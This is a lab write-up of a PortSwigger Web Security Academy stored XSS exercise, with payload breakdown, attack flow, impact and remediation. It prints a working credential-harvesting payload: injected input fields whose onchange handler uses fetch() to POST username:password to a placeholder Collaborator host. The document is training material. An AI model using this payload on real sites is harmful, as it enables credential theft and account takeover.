# Stored XSS — Capturing Credentials Through Injected Input Fields

## 1. Vulnerability Overview

**Vulnerability Type:** Stored Cross-Site Scripting (Stored XSS)  
**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Practitioner  
**Status:** Not Solved — Requires Burp Suite Professional and Burp Collaborator's default public server.

This lab demonstrates how Stored XSS can be exploited to capture another user's login credentials through injected HTML input fields and an external OOB communication channel.

Stored XSS occurs when an application stores attacker-controlled input and later renders it in another user's browser without properly preventing script execution.

In this scenario:

1. An attacker submits a malicious comment.
2. The application stores the comment.
3. A simulated victim views the comments.
4. The injected HTML creates username and password input fields.
5. When the victim enters credentials, JavaScript captures the entered values.
6. The browser sends the credentials to an external Burp Collaborator server.
7. The attacker retrieves the credentials and uses them to log in as the victim.

Unlike cookie-based session theft, this attack captures credentials entered into the injected input fields.

## 2. Source & Sink Identification

### Source

The source is the user-controlled blog comment functionality.

- Functionality: Blog comments
- Input: Comment content
- Storage: Server-side stored comment

The attacker submits HTML containing input fields and JavaScript event handlers.

### Sink

The sink is the browser-side rendering of the stored comment.

The application renders the submitted HTML without adequately preventing injected HTML elements and JavaScript event handlers from executing.

The injected elements become part of the victim's browser DOM.

## 3. Vulnerable Code Analysis

The vulnerability exists because the application allows attacker-controlled HTML and JavaScript to be rendered in another user's browser.

Instead of treating the comment as plain text, the browser interprets the injected input elements as actual HTML elements.

The attacker can therefore create input fields inside the comment.

The important part is that the attack does not directly extract credentials from the application's original login form.

Instead, it injects additional username and password fields into the page and captures values entered into those fields.

When the password field changes, its JavaScript event handler executes and transmits the entered information to Burp Collaborator.

## 4. Proof of Concept (PoC)

### Step 1: Generate a Burp Collaborator Domain

Using Burp Suite Professional:

1. Open the Collaborator tab.
2. Click **Copy to clipboard**.
3. Copy the generated unique Collaborator subdomain.

The generated subdomain will act as the external destination for captured credentials.

**Important:** This lab specifically requires Burp Collaborator's default public server because the Academy firewall blocks interactions with arbitrary external systems.

### Step 2: Inject the Credential-Capturing Payload

Replace `BURP-COLLABORATOR-SUBDOMAIN` with your generated Collaborator subdomain.

```html
<input name=username id=username>
<input type=password name=password
onchange="if(this.value.length)
fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
    method:'POST',
    mode:'no-cors',
    body:username.value+':'+this.value
});">
```

Submit this payload as a blog comment.

### Step 3: Victim Interaction

When the simulated victim views the affected comment, the injected input fields are rendered in the browser.

The username and password fields can receive the victim's credentials.

When the password field's value changes and the `change` event fires, the JavaScript handler executes.

It collects:

- `username.value`
- `this.value`

These values are combined and transmitted through an HTTP POST request to the Collaborator domain.

### Step 4: Retrieve the Credentials

1. Open Burp Collaborator.
2. Click **Poll now**.
3. Find the incoming HTTP interaction.
4. Inspect the HTTP request details.
5. Examine the POST request body.

The request body should contain data in the following format:

```text
username:password
```

The actual values will be the simulated victim's credentials.

### Step 5: Log In as the Victim

Take note of the captured username and password.

Return to the lab's login functionality and authenticate using the captured credentials.

If authentication succeeds, the lab should be solved.

## 5. Payload Breakdown

Complete payload:

```html
<input name=username id=username>
<input type=password name=password
onchange="if(this.value.length)
fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
    method:'POST',
    mode:'no-cors',
    body:username.value+':'+this.value
});">
```

### 1. Username Input

```html
<input name=username id=username>
```

Creates a username input field.

- `input`: Creates an input element.
- `name=username`: Assigns the field a name.
- `id=username`: Gives the element an identifier.

The JavaScript can access the entered username through `username.value` in browsers that expose the element through its ID as a named window property.

### 2. Password Input

```html
<input type=password name=password>
```

Creates a password input field.

- `type=password`: Displays entered characters as masked characters.
- `name=password`: Assigns the field a name.

The victim can enter a password into this field.

### 3. onchange Event

```javascript
onchange="..."
```

The `change` event handler executes when the password input's value has changed and the change is committed, commonly when the user moves focus away from the field.

This event is used to trigger the credential transmission.

It is important to understand that the handler does not execute continuously for every keystroke.

### 4. Condition

```javascript
if(this.value.length)
```

Checks whether the password field contains at least one character.

Here:

- `this` refers to the password input element.
- `this.value` represents its current value.
- `.length` represents the number of characters.

If the field is not empty, the condition evaluates to true and the code inside executes.

### 5. fetch()

```javascript
fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
```

The `fetch()` API initiates an HTTP request.

The destination is the unique Burp Collaborator subdomain rather than the original blog application.

This creates the external communication channel needed to retrieve the captured data.

### 6. HTTP POST Method

```javascript
method:'POST',
```

Specifies that the browser should send the request using HTTP POST.

POST is useful because the attacker wants to transmit information inside the request body.

### 7. no-cors Mode

```javascript
mode:'no-cors',
```

Allows a restricted cross-origin request without requiring the JavaScript to read the response.

The attacker only needs the outgoing request to reach Collaborator.

It does not disable all browser security restrictions.

### 8. Credential Collection

```javascript
body:username.value+':'+this.value
```

This is the most important part of the payload.

`username.value` retrieves the value entered into the username field.

`this.value` retrieves the value entered into the password field.

The `+` operator joins the two values into a single string.

The `':'` adds a colon between them.

For example:

```text
admin:example-password
```

This combined string becomes the HTTP POST request body.

### 9. Closing Syntax

```javascript
});
```

Closes the `fetch()` call and its configuration object.

## 6. Attack Flow

1. Attacker identifies Stored XSS in the blog comment functionality.
2. Attacker generates a unique Burp Collaborator subdomain.
3. Attacker injects username and password input fields with an event handler.
4. Application stores the malicious comment.
5. Simulated victim views the affected blog post.
6. Injected input fields appear in the victim's browser.
7. Victim enters credentials into the injected fields.
8. Password field's `change` event triggers JavaScript execution.
9. JavaScript retrieves the username and password values.
10. The values are combined into a single string.
11. Browser sends an HTTP POST request to Burp Collaborator.
12. Attacker polls Collaborator and inspects the request body.
13. Attacker obtains the victim's credentials.
14. Attacker logs in using the captured credentials.

## 7. Impact

Successful exploitation may allow an attacker to:

- Capture usernames and passwords entered into injected fields.
- Compromise user accounts.
- Impersonate authenticated users.
- Access sensitive account information.
- Potentially compromise privileged accounts.
- Use captured credentials against other services if users reuse passwords.

The actual impact depends on the victim's interaction, application privileges, and authentication security.

## 8. Remediation

### 1. Context-Aware Output Encoding

Encode untrusted input before rendering it in HTML.

### 2. HTML Sanitization

If HTML is intentionally supported in comments, use a trusted sanitization library with a strict allowlist.

### 3. Avoid Unsafe DOM Manipulation

Use safe DOM APIs such as `textContent` when rendering user-generated content as plain text.

### 4. Content Security Policy (CSP)

Implement a restrictive CSP to reduce the impact of injected scripts and unauthorized external connections.

### 5. Secure Authentication Practices

Implement secure authentication controls, including MFA, rate limiting, and appropriate session management.

### 6. Protect Against Credential Phishing

Educate users about suspicious input fields and unexpected credential requests within application content.

## 9. Key Learning Points

- Stored XSS can be used for more than session cookie theft.
- Injected HTML can create additional input fields inside a vulnerable page.
- JavaScript event handlers can capture values entered into injected fields.
- The `change` event can trigger code when an input value is changed and committed.
- `this.value` accesses the current input element's value.
- `username.value` accesses the username field's value through its named element reference.
- `fetch()` can transmit collected data through an external HTTP request.
- Burp Collaborator provides an OOB channel for receiving the captured information.
- OOB callbacks allow testing without directly observing the victim's browser.
- Credential harvesting and cookie exfiltration are two different XSS exploitation techniques.

**Final Takeaway:**

Stored XSS can be exploited to capture credentials through injected HTML input fields and JavaScript event handlers.

The key lesson is that an XSS vulnerability can allow an attacker to manipulate the victim's browser interface and capture information entered into attacker-controlled elements, not just access information already stored in browser cookies.
